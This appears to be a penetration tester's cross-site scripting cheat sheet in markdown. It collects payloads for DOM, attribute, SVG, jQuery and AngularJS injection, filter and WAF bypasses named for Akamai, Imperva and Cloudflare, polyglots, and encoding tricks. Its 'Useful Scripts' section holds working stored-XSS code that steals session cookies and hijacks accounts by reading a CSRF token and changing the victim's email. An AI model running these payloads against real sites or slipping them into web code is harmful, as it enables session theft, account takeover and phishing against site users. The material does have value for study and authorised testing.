# Cross-Site Scripting (XSS)

When using Chrome, from version 92 onward, cross-origin iframes are prevented from calling `alert()`; use instead `print()` for PoC.

An alternative to `%0D%0A` when space are escaped/encoded is to use the hyphen `-`.

It's possible to force focus on an element by using `iframe` like follows (useful for phishing):

```html
<iframe src=https://targetvulnerablesite onload="setTimeout(()=>this.src=this.src+'#x',500)">
```

It's also possible to force some user action by using `iframe` like follows:

```HTML
<iframe src =my-account onload = this.contentDocument.forms[1].submit() >
```

Useful resources:

- [Shazzer](https://shazzer.co.uk/)
### DOM Cross-Site Scripting

The `innerHTML` sink doesn't accept `script` elements on any modern browser, nor will `svg onload` events fire.

DOM XSS common sources:

```javascript
document.URL
document.documentURI
document.URLUnencoded
document.baseURI
location
document.cookie
document.referrer
window.name
history.pushState
history.replaceState
localStorage
sessionStorage
IndexedDB (mozIndexedDB, webkitIndexedDB, msIndexedDB)
Database
```

DOM XSS common sinks:

```javascript
document.write()
document.writeln()
document.domain
element.innerHTML
element.outerHTML
element.insertAdjacentHTML
element.onevent
```

### src Attribute XSS

XSS on  `src` attribute:

```html
<script src="data:,alert(1)"> </script>
<script src="javascript:new Function['PoC'].find(alert)"></script>
```



### Hidden Input XSS 

XSS on hidden-type input:

```php
// Vulnerable to accesskey + onclick
// Not vulnerable to type overwriting
// ?xss=" accesskey=X onclick=alert(1);//
<input type="hidden" value="<?= $_GET['xss'] ?>" /> 

// Vulnerable to type overwriting
// ?xss=" type=image src=x onerror=alert(1);//
<input value="<?= $_GET['xss'] ?>" type="hidden" /> 
```

Another payload using `oncontentvisibilityautostatechange` attribute (works on Chrome and Edge):

```html
<input type=hidden
oncontentvisibilityautostatechange=alert(1)
style=content-visibility:auto>
```

### Phone Number Input XSS

If the library parses phone numbers according to RFC and accepts optional parameters such as "phone-context":

```html
10203040;𝐩𝐡𝐨𝐧𝐞-𝐜𝐨𝐧𝐭𝐞𝐱𝐭=<𝐬𝐜𝐫𝐢𝐩𝐭>𝐚𝐥𝐞𝐫𝐭(1)</𝐬𝐜𝐫𝐢𝐩𝐭>
```

### Content-Type abuse

Take a look there: [Content-Type that can be used for XSS](https://github.com/BlackFan/content-type-research/blob/master/XSS.md).

If content-type is `image/svg+xml`:

```svg
<!DOCTYPE svg [
	<!ENTITY lol "alert(1)">
	<!ENTITY a "data:,&lol;">
]>

<svg width="200" height="188" xmlns="http://www.w3.org/2000/svg">
	<script href="&a;"></script>
</svg>
```

### Javascript URL XSS

When the payload gets reflected into the value of a **Javascript URL** (`javascript:`), even though keys chars such as brackets, single quote, double quotes, etc. reflect in the URL-encoded form, they still might be interpreted and therefore allow to perform XSS attacks:

```html
<!-- Example: -->
<a href="javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d4%26REFLECTED_VALUE'}).finally(_ => window.location = '/')">

<!-- Even though the single quote is URL-encoded (%27), -->
<!-- when the javascript: content is interpeted, it breaks the string and allows to inject additional code  -->
<a href="javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d4%26%27},x%3dx%3d%3e{throw/**/onerror%3dalert,1337},toString%3dx,window%2b%27%27,{x%3a%27'}).finally(_ => window.location = '/')">
```

When there reflection happens in an attribute value, it's possible to use HTML encoding to bypass escaping and filters.

### jQuery DOM XSS

Common jQuery sinks:

```javascript
add()
after()
append()
animate()
attr()
insertAfter()
insertBefore()
before()
html()
prepend()
replaceAll()
replaceWith()
wrap()
wrapInner()
wrapAll()
has()
constructor()
init()
index()
jQuery.parseHTML()
$.parseHTML()
```

jQuery can be vulnerable via the `$()` selector sink if the attacker has full control over its input from a source that doesn't require a `#` prefix. The `$()` would create a new DOM element if the specified selector does not exists:

```javascript
$(<injected payload>) // Working
Example: $('<img src=x onerror=alert(1)>')

$('#' +<injected payload>) // Not Working
Example: $('#<img src=x onerror=alert(1)>')
```

Exploit jQuery `hashchange` event handler:

```javascript
// Vulnerable Code
$(window).on('hashchange', function(){
	var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
	if (post) post.get(0).scrollIntoView();
});
```

- **Exploit (Self-XSS)**: Change from `https://vulnreablesite` to `https://vulnreablesite/#<img src=1 onerror=alert(1)>`
- **Exploit (PoC XSS)**:`<iframe src="https://vulnerable-website.com#" onload="this.src+='<img src=1 onerror=alert(1)>'">`

### Angular JS XSS

Exploit AngularJS `ng-app` directive; if any HTML node has the `ng-app` directive then anywhere within this node or its children a `{{javascript exception}}` string is found, it is interpreted by AngularJS.

Example:

```html
<html>
<head>...</head>
<body>
...
	<div ng-app>
	...
		<p>{{constructor.constructor('alert(1)')()}}</p>
	...
	</div>
...
</body>
</html>
```

### Useful Scripts
Stored XSS payload exiltrating cookie or making the victim perform some actions:

```javascript
// Cookie exfiltration

window.addEventListener('DOMContentLoaded', (event) => {

	var xhr = new XMLHttpRequest();
	xhr.open("POST", "post/comment", true);
	
	var formData2 = new FormData();
	formData2.append("csrf", document.getElementsByName("csrf")[0].value);
	formData2.append("postId", 9);
	formData2.append("comment", document.cookie);
	formData2.append("name", "pwned");
	formData2.append("email", "test@test.test");
	formData2.append("website", "http://test.test");
	xhr.send(formData);

});
```


Stored XSS payload making the victim perform some actions:
```javascript
// www-form-urlencoded + perfom actions
window.addEventListener('DOMContentLoaded', (event) => {

	var xhr1 = new XMLHttpRequest();
	xhr1.open("GET","my-account",true);
	xhr1.onreadystatechange = function() {
	
		if (this.readyState == 4 && this.status == 200) {
			var parser = new DOMParser();
			var myAccountDoc = parser.parseFromString(xhr1.responseText, "text/html");
			var csrf = myAccountDoc.getElementsByName("csrf")[0].value;
			var xhr2 = new XMLHttpRequest();
			
			xhr2.open("POST","my-account/change-email",true);
			xhr2.setRequestHeader("Content-Type","application/x-www-form-urlencoded");
			
			var data = "email=pwned@normal-user.net&csrf="+csrf;
			xhr2.send(data);
		}
	};
	
	xhr1.send();
});
```

### Bypasses

Prepend additional `<`:

```html
<<script>alert(1)/script>
```

Remove closing tag :

```html
<script>alert(1)
```

Double open angle brackets:

```html
<iframe src=http://malicious.com <
```

Use uncommon tags such as `<style>`:

```html
<STYLE>.classname{background-image:url("javascript:alert('XSS')");}</style>
```

Use extra characters:

```html
<a aa aaa aaaa aaaaa aaaaaa aaaasaa aaaaaaaa aaaaaasaaa href=javascript:alert(1)>xss</a>
```

Use octal encoding:

```html
javascript:74163166147401571561541571411447514115414516216450615176
```


Uppercase XSS with Unicode entity:

```html
<SVG ONLOAD=&#97&#108&#101&#114&#116(1)>
```

SVG XSS when all events handler and the href attribute are blocked (requires interaction):

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>
```

No parenthesis:

- [Invoking a function without parentheses - StackOverflow](https://stackoverflow.com/questions/35949554/invoking-a-function-without-parentheses)
- [The seventh way to calla a javascript function without parentheses](https://portswigger.net/research/the-seventh-way-to-call-a-javascript-function-without-parentheses)
- [Executing non-alphanumeric javascript without parenthesis](https://portswigger.net/research/executing-non-alphanumeric-javascript-without-parenthesis)

```javascript
alert`1337` // backticks replace brackets

throw onerror=alert,1337

onerror=alert;throw 1

Function`x${'alert\x281337\x29'}x```

'alert\x281337\x29'instanceof{[Symbol['hasInstance']]:eval}

valueOf=alert;window+''

x=new DOMMatrix;matrix=alert;x.a=1337;location='javascript'+':'+x

// or any DOMXSS sink such as location=name
```

Polyglots:

```HTML
1'"--><A HRef AutoFocus OnFocus​=alert(1)//> # HTML Context
1<​/Script><​Script>1/*'/*\'/**//alert(1)// # JS Context
```

HTML entities used as JS variables:

```HTML
<img src=data: onerror=&Xopf;=alert;&Xopf; (1)>

xss"><iframe srcdoc="%26lt;script>;prompt`${document.domain}`%26lt;/script>'>
```

Bypass Akamai, Imperva and CloudFlare:

```html
<A HRef=//X55.is AutoFocus %26%2362 OnFocus%0C=import(href)>
```

Bypass CloudFlare:

```html
<svg onload=alert&#0000000040document.cookie)>
```

Every HTML tag has the `baseURI` property. Using `<base>` allows you to change the `baseURI`:

```HTML
<base href=x:alert(1) onfocus=eval(baseURI) tabindex=1 style=display:block autofocus>
```

No spaces and quotes abusing regex:

```HTML
<svg/onload=parent [/al/.source+/ert/.source] (1)>
```

No spaces, quotes and + sign abusing regex:

```HTML
<svg/onload=parent(/al/.source.concat(/ert/.source)] (2)>
```

No spaces and using **Zero Width No-Break Space html entity**:

```HTML
<img/src/onerror=alert&#xFEFF;(1)>
```

Using **Reflection**:

```HTML
<a nope="%26quot;x%26quot;"onmouseover="Reflect.get(frames,'ale'+'rt')
(Reflect get(document,'coo'+ 'kie'))">
```

Using No spaces + case variation + **double assignment**:

```html
"><img/src="X"/OnErRor=x=alert`XSS`><!-
```

No `>` and  char limit to 35:

```html
<svg onload="alert(1)" <="" svg=""
```

HTML encoding:

```html
<a/href=j&Tab;a&Tab;v&Tab;asc&NewLine;ri&Tab;pt&colon;&lpar;a&Tab;l&Tab;e&Tab;r&Tab;t&Tab;(document.domain)&rpar;>clickme</a>
```

Use `top`, the top-level window object in browser:

```HTML
javascript:top['ale'+'rt'](top['doc'+'ument']['dom'+'ain']);

# URL Encoded with some LF
%0Ajavascript%3Ato%0ap%5B%27ale%27%2B%27rt%27%5D%28top%5B%27doc%27%2B%27ument%27%5D%5B%27dom%27%2B%27ain%27%5D%29%3B%0A/%0A/%0A
```

Encoding bypasses:

```html
%C0%BCscript>alert(1)</script>
%E0%80%BCscript>alert(1)</script>
%F0%80%80%BCscript>alert(1)</script>
%F8%80%80%80%BCscript>alert(1)</script>
%FC%80%80%80%80%BCscript>alert(1)</script>
```

Miscellaneous payloads:

```html
<p style="height:100px" onwheel="self['al'+'ert'](self['ev'+'al']
('docu'+'ment.coo'+'kie')"></p>

# Close a JS Comment with svg data
<svg>  
<​script>  
/*  
<![CDATA[*]]><![CDATA[/]]>alert(1)-/\*/  
<​/script>
```

Useful resources:

 - [XSSChallengeWiki](https://github.com/cure53/XSSChallengeWiki/wiki/prompt.ml)
